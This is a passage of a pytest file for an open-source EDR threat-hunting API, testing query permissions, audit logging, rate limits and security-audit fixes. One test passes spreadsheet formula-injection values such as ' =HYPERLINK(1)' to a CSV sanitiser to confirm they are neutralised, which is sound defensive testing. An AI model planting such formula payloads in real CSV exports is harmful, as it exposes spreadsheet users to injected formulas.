    assert saved["ref"] not in {q["ref"] for q in other_lib}
    # Runs by reference, with the saved default.
    result = run(api, analyst, body["sql"], query_ref=saved["ref"])
    assert result["status"] == "done" and as_dicts(result)[0]["process_name"] == "curl"
    # Sharing with the organisation is an administrator's call.
    r = api.patch(f"/api/hunt/queries/{saved['id']}", json={"visibility": "tenant"}, headers=auth(analyst))
    assert r.status_code == 403
    r = api.patch(f"/api/hunt/queries/{saved['id']}", json={"visibility": "tenant"}, headers=auth(admin))
    assert r.status_code == 200 and r.json()["visibility"] == "tenant"
    assert api.get(f"/api/hunt/queries/{saved['id']}", headers=auth(other)).json()["editable"] is False
    assert api.delete(f"/api/hunt/queries/{saved['id']}", headers=auth(other)).status_code == 403
    # An invalid SQL or an undeclared variable is refused with its position.
    bad = {**body, "title": "x" + body["title"], "sql": "SELECT * FROM process SETTINGS a = 1"}
    r = api.post("/api/hunt/queries", json=bad, headers=auth(analyst))
    assert r.status_code == 422 and r.json()["error"]["detail"]["line"] == 1
    r = api.post(
        "/api/hunt/queries", json={**bad, "sql": "SELECT * FROM process WHERE x = $$Other$$"}, headers=auth(analyst)
    )
    assert r.status_code == 422 and r.json()["error"]["code"] == "variable_unknown"
    r = api.post("/api/hunt/queries", json={**body, "visibility": "tenant"}, headers=auth(analyst))
    assert r.status_code == 403
    assert api.delete(f"/api/hunt/queries/{saved['id']}", headers=auth(admin)).status_code == 204


def test_live_queries_saved_here_stay_live_discover_queries(api, world):
    analyst, admin = login(api, world["analyst"]), login(api, world["admin"])
    live = {
        "title": f"Processos ao vivo {uuid.uuid4().hex[:6]}",
        "category": "process",
        "source": "live",
        "os": ["linux"],
        "sql": "SELECT pid, name FROM processes WHERE name = $$name$$",
        "variables": [{"name": "name", "type": "process_name", "default": "sshd"}],
        "visibility": "tenant",
    }
    r = api.post("/api/hunt/queries", json=live, headers=auth(admin))
    assert r.status_code == 201, r.text
    saved = r.json()
    ld = api.get("/api/live-discover/queries", headers=auth(analyst)).json()["items"]
    assert saved["id"] in {q["id"] for q in ld}
    datalake = api.post(
        "/api/hunt/queries",
        json={
            "title": f"DL {uuid.uuid4().hex[:6]}",
            "source": "datalake",
            "sql": "SELECT * FROM process",
            "visibility": "private",
        },
        headers=auth(analyst),
    ).json()
    ld = api.get("/api/live-discover/queries", headers=auth(analyst)).json()["items"]
    assert datalake["id"] not in {q["id"] for q in ld}  # never offered to the agents
    assert api.get(f"/api/live-discover/queries/{datalake['id']}", headers=auth(analyst)).status_code == 404
    r = api.post("/api/hunt/queries", json={**live, "title": "sem os", "os": []}, headers=auth(admin))
    assert r.status_code == 422
    r = api.post("/api/hunt/runs", json={"sql": live["sql"], "query_ref": saved["ref"]}, headers=auth(analyst))
    assert r.status_code == 422 and r.json()["error"]["code"] == "live_query"


# ----------------------------------------------------------------------------- device_dim


def test_device_dim_follows_enroll_status_and_sync(api, gw):
    tenant = make_tenant()
    device = enroll(gw, make_enrollment_token(tenant), hostname="dim-host-1")

    def current() -> tuple:
        rows = (
            clickhouse.client()
            .query(
                "SELECT argMax(hostname, updated_at), argMax(os, updated_at) FROM device_dim "
                "WHERE device_id = {d:String}",
                parameters={"d": device["device_id"]},
            )
            .result_rows
        )
        return rows[0]

    assert current() == ("dim-host-1", "linux")
    from openedr.db import session_scope
    from openedr.models import Device

    with session_scope() as db:
        db.get(Device, uuid.UUID(device["device_id"])).hostname = "dim-host-renamed"
    assert device_dim.sync() >= 1
    assert current() == ("dim-host-renamed", "linux")
    assert device_dim.sync() == 0  # nothing left to copy


def test_a_run_left_behind_by_a_restart_is_closed_and_audited(api, world):
    from sqlalchemy import select

    from openedr.db import session_scope
    from openedr.models import AuditEvent, HuntRun, User

    token = login(api, world["analyst"])
    run_id = uuid.uuid4()
    with session_scope() as db:
        user = db.execute(select(User).where(User.username == world["analyst"])).scalar_one()
        db.add(
            HuntRun(
                id=run_id,
                tenant_id=world["ta"],
                created_by=user.id,
                name="órfã",
                sql="SELECT 1 FROM process",
                sql_sha256=hunt.sha256("SELECT 1 FROM process"),
                window_from=NOW - timedelta(hours=1),
                window_to=NOW,
                row_limit=10,
                status="running",
                query_id=f"hunt-{run_id}",
                started_at=NOW - timedelta(minutes=10),
                expires_at=NOW + timedelta(hours=1),
            )
        )
    body = api.get(f"/api/hunt/runs/{run_id}", headers=auth(token)).json()
    assert body["status"] == "error" and body["error"]["code"] == "interrupted"
    with session_scope() as db:
        audit_row = db.execute(
            select(AuditEvent).where(AuditEvent.action == "hunt.run", AuditEvent.target_id == str(run_id))
        ).scalar_one()
        assert audit_row.outcome == "failure" and audit_row.detail["error"] == "interrupted"


def test_documented_examples_run(api, world):
    """Every SQL example of docs/features/hunting-sql.md passes the validator and runs."""
    import re
    from pathlib import Path

    doc = (Path(__file__).resolve().parents[2] / "docs" / "features" / "hunting-sql.md").read_text()
    examples = [
        b for b in re.findall(r"```sql\n(.*?)```", doc, re.S) if b.lstrip().upper().startswith(("SELECT", "WITH"))
    ]
    assert len(examples) >= 5
    samples = {"Hashes": ("list_string", [SHA]), "IP": ("ip", "198.51.100.7")}
    token = login(api, world["analyst"])
    for sql in examples:
        names = hunt.analyze(sql).variables
        variables = [
            {"name": n, "type": samples.get(n, ("string", ""))[0], "value": samples.get(n, ("string", ""))[1]}
            for n in names
        ]
        if "Ignore when > N Duplicates" in names:
            variables = [v for v in variables if v["name"] != "Ignore when > N Duplicates"]
            variables.append({"name": "Ignore when > N Duplicates", "type": "int", "value": 1000})
        body = run(api, token, sql, variables=variables)
        assert body["status"] == "done", (sql, body["error"])


# ----------------------------------------------------------------------------- security audit of PR #151


def test_owner_connection_is_refused_without_the_test_flag(api, world, monkeypatch):
    """A2: with owner credentials and no explicit test flag the analyst's SQL never runs (503, nothing recorded)."""
    monkeypatch.setattr(get_settings(), "hunt_owner_fallback", False)
    token = login(api, world["analyst"])
    r = api.post("/api/hunt/runs", json={"sql": "SELECT 1 FROM process"}, headers=auth(token))
    assert r.status_code == 503 and r.json()["error"]["code"] == "hunting_unavailable"
    r = api.post("/api/hunt/validate", json={"sql": "SELECT 1 FROM process"}, headers=auth(token))
    assert r.status_code == 503
    monkeypatch.setattr(get_settings(), "hunt_owner_fallback", True)
    monkeypatch.setattr(get_settings(), "environment", "production")
    with pytest.raises(ApiError) as err:
        clickhouse.hunt_client(str(world["ta"]))
    assert err.value.code == "hunting_unavailable"  # never in production, whatever the flag says


def test_run_start_is_audited_with_the_sql(api, world):
    from sqlalchemy import select

    from openedr.db import session_scope
    from openedr.models import AuditEvent

    token = login(api, world["analyst"])
    sql = "SELECT process_name FROM process WHERE process_name = 'bash'"
    body = run(api, token, sql)
    with session_scope() as db:
        start = db.execute(
            select(AuditEvent).where(AuditEvent.action == "hunt.run.start", AuditEvent.target_id == body["id"])
        ).scalar_one()
    assert start.detail["sql"] == sql and start.detail["sql_sha256"] == hunt.sha256(sql)


def test_a_changed_reference_is_not_shown_as_the_reference(api, world):
    """B2."""
    token = login(api, world["analyst"])
    ref = "system:dl_process_events_linux"
    same = run(api, token, hunt.system_query(ref)["sql"], query_ref=ref)
    assert same["ref_matches"] is True and same["name"] == hunt.system_query(ref)["title"]
    other = run(api, token, "SELECT 1 AS x FROM process LIMIT 1", query_ref=ref)
    assert other["ref_matches"] is False and other["name"].endswith("(modificada)")


def test_rate_limit_tenant_cap_and_result_quota(api, world, monkeypatch):
    """M3 and B5."""
    tenant = world["ta"]
    _, fresh = make_user(tenant, "analyst")
    token = login(api, fresh)
    monkeypatch.setattr(hunt, "RUNS_PER_MINUTE", 2)
    for _ in range(2):
        assert run(api, token, "SELECT 1 FROM process LIMIT 1")["status"] == "done"
    r = api.post("/api/hunt/runs", json={"sql": "SELECT 1 FROM process"}, headers=auth(token))
    assert r.status_code == 429 and r.json()["error"]["code"] == "rate_limited"
    monkeypatch.setattr(hunt, "RUNS_PER_MINUTE", 1000)
    monkeypatch.setattr(hunt, "RESULT_BYTES_PER_TENANT_DAY", 1)
    r = api.post("/api/hunt/runs", json={"sql": "SELECT 1 FROM process"}, headers=auth(token))
    assert r.status_code == 429 and r.json()["error"]["code"] == "result_quota"
    monkeypatch.setattr(hunt, "RESULT_BYTES_PER_TENANT_DAY", 10**12)
    monkeypatch.setattr(hunt, "MAX_ACTIVE_RUNS_PER_TENANT", 1)
    slow = "SELECT count() FROM process, numbers(1000000) AS a, numbers(1000000) AS b"
    first = api.post("/api/hunt/runs", json={"sql": slow}, headers=auth(token))
    assert first.status_code == 202
    other = login(api, world["analyst2"])
    r = api.post("/api/hunt/runs", json={"sql": slow}, headers=auth(other))
    assert r.status_code == 429 and r.json()["error"]["code"] == "too_many_runs_tenant"
    assert api.delete(f"/api/hunt/runs/{first.json()['id']}", headers=auth(token)).status_code == 200


def test_long_time_column_and_sanitized_errors(api, world):
    """B4 and I1."""
    token = login(api, world["analyst"])
    alias = "t" * 300
    body = run(api, token, f"SELECT time AS {alias} FROM process LIMIT 1")  # noqa: S608 - test literal
    assert body["status"] == "done" and body["time_column"] is None
    body = run(api, token, "SELECT no_such_column FROM file")
    msg = body["error"]["message"]
    db = get_settings().clickhouse_database
    assert body["error"]["code"] == "sql_invalid" and "no_such_column" in msg
    assert db not in msg and "_proc" not in msg and "scope" not in msg.lower() and "getSetting" not in msg


def test_device_dim_rows_from_the_future_lose_to_the_sync(gw):
    """B6: a row dated in the future (wrong clock) would win forever; the sync deletes it and rewrites the device."""
    tenant = make_tenant()
    device = enroll(gw, make_enrollment_token(tenant), hostname="dim-clock-ok")
    clickhouse.client().insert(
        "device_dim",
        [[str(tenant), device["device_id"], "from-the-future", "linux", "x", NOW + timedelta(days=1)]],
        column_names=device_dim.COLUMNS,
    )

    def current() -> str:
        return (
            clickhouse.client()
            .query(
                "SELECT argMax(hostname, updated_at) FROM device_dim WHERE device_id = {d:String}",
                parameters={"d": device["device_id"]},
            )
            .result_rows[0][0]
        )

    assert current() == "from-the-future"
    device_dim.sync()  # deletes the future row; the enrolled one is then current again
    assert current() == "dim-clock-ok"


def test_live_discover_saves_private_unless_admin_and_names_per_owner(api, world):
    """B1 and I3."""
    analyst, other, admin = (login(api, world[k]) for k in ("analyst", "analyst2", "admin"))
    body = {"name": f"LD {uuid.uuid4().hex[:6]}", "sql": "SELECT pid, name FROM processes"}
    mine = api.post("/api/live-discover/queries", json=body, headers=auth(analyst))
    assert mine.status_code == 201 and mine.json()["visibility"] == "private"
    assert api.get(f"/api/live-discover/queries/{mine.json()['id']}", headers=auth(other)).status_code == 404
    # The same name for another user is not a conflict (it would reveal a private title).
    theirs = api.post("/api/live-discover/queries", json=body, headers=auth(other))
    assert theirs.status_code == 201
    shared = api.post("/api/live-discover/queries", json={**body, "name": body["name"] + "!"}, headers=auth(admin))
    assert shared.json()["visibility"] == "tenant"
    # An analyst editing a shared query cannot keep it shared.
    from openedr.db import session_scope
    from openedr.models import SavedQuery

    with session_scope() as db:
        db.get(SavedQuery, uuid.UUID(mine.json()["id"])).visibility = "tenant"
    r = api.patch(f"/api/hunt/queries/{mine.json()['id']}", json={"description": "x"}, headers=auth(analyst))
    assert r.status_code == 403
    r = api.patch(
        f"/api/hunt/queries/{mine.json()['id']}",
        json={"description": "x", "visibility": "private", "os": ["linux"]},
        headers=auth(analyst),
    )
    assert r.status_code == 200 and r.json()["visibility"] == "private"


def test_csv_cells_with_leading_spaces_are_neutralised():
    """I5."""
    from openedr.api.routes_queries import _csv_cell

    assert _csv_cell(" =HYPERLINK(1)") == "' =HYPERLINK(1)"
    assert _csv_cell("\t+1") == "'\t+1"
    assert _csv_cell("ok =1") == "ok =1"


def test_variable_defaults_reach_the_console_as_text():
    """The console edits a default as text: a number in the library (``1000``) broke the query page."""
    for query in hunt.system_library():
        for var in query["variables"]:
            assert var["default"] is None or isinstance(var["default"], str), (query["ref"], var["name"])
    generic = hunt.system_query("system:dl_process_generic_linux")
    assert generic is not None
    assert {v["name"]: v["default"] for v in generic["variables"]}["Ignore when > N Duplicates"] == "1000"
    assert hunt.VariableDef(name="N", type="int", default=5).default == "5"
    assert hunt.VariableDef(name="L", type="list_string", default=["a", "b"]).default == "a, b"
    assert hunt.VariableDef(name="B", default=True).default == "true"
    assert hunt.VariableDef(name="E").default is None
